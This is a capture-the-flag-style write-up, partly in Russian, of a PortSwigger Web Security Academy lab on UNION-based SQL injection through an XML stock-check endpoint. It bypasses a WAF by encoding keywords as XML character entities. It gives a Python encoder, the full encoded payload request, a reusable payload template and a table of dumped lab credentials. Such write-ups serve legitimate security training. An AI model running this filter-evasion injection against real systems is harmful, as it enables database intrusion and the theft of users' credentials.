# SQL Injection with Filter Bypass via XML Encoding

**Platform:** PortSwigger WSA | **Category:** Web / SQLi | **Difficulty:** Practitioner | **Date:** 2026-04-26 | **Status:** ✅

---

## Target
- **Host:** `0a1d00bb032d7b7182196ffd00aa00f2.web-security-academy.net`
- **Уязвимость:** SQL Injection (UNION-based) + WAF bypass через XML encoding

---

## Суть

На странице товара есть кнопка Check stock — она шлёт POST-запрос с XML-телом. Значение `<storeId>` вставляется в SQL без проверки. WAF блокирует слова `UNION`, `SELECT`, но XML позволяет кодировать буквы как `&#85;` (`U`), `&#78;` (`N`) и т.д. — WAF не распознаёт, XML-парсер раскодирует сам, SQL получает нормальный запрос.

---

## Разведка

### Что нашли
- JS-файл `/resources/js/xmlStockCheckPayload.js` — раскрывает формат запроса: данные формы оборачиваются в XML и шлются как `Content-Type: application/xml`
- Значение тега вставляется в XML напрямую без экранирования → инъекция

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/product/stock` | POST | Проверка остатков, принимает XML |

---

## Эксплуатация

**1.** Проверили что эндпоинт работает — ответ `27 units`

**2.** Попробовали сырой SQL — `"Attack detected"`, WAF блокирует

**3.** Закодировали пейлоад: только буквы → `&#N;`, одинарные кавычки заменили на `chr(126)`

```python
payload = "1 UNION SELECT username || chr(126) || password FROM users"
encoded = ''.join(f'&#{ord(c)};' if c.isalpha() else c for c in payload)
```

**4.** Отправили в `<storeId>` — WAF пропустил, SQL выполнился

### Итоговый пейлоад
```xml
POST /product/stock
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>1</productId>
  <storeId>1 &#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; &#117;&#115;&#101;&#114;&#110;&#97;&#109;&#101; || &#99;&#104;&#114;(126) || &#112;&#97;&#115;&#115;&#119;&#111;&#114;&#100; &#70;&#82;&#79;&#77; &#117;&#115;&#101;&#114;&#115;</storeId>
</stockCheck>
```

---

## Лут

| Что | Значение |
|-----|----------|
| administrator | `yp7o3byi7od8dp5noc5d` |
| wiener | `vzcg1pbn6swe03cvp6tg` |
| carlos | `8255nm2uo7wklxaoxmzu` |

---

## Вывод

- XML-кодирование букв (`&#N;`) обходит WAF — парсер раскодирует сам, фильтр не видит SQL
- Если WAF блокирует кавычки — использовать `chr(N)` вместо строкового литерала
- XML-эндпоинты часто уязвимы: значения тегов идут в запросы без параметризации

---

## Пейлоады на будущее

```python
# Закодировать любой SQL под XML
payload = "UNION SELECT username || chr(126) || password FROM users"
encoded = ''.join(f'&#{ord(c)};' if c.isalpha() else c for c in payload)
```

```xml
<!-- Шаблон запроса -->
POST /product/stock
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>1</productId>
  <storeId>1 [ENCODED_PAYLOAD]</storeId>
</stockCheck>
```

```
# Вместо строк — chr(N)
chr(126) = ~
chr(58)  = :
chr(32)  = пробел
```

---

## References
- https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding
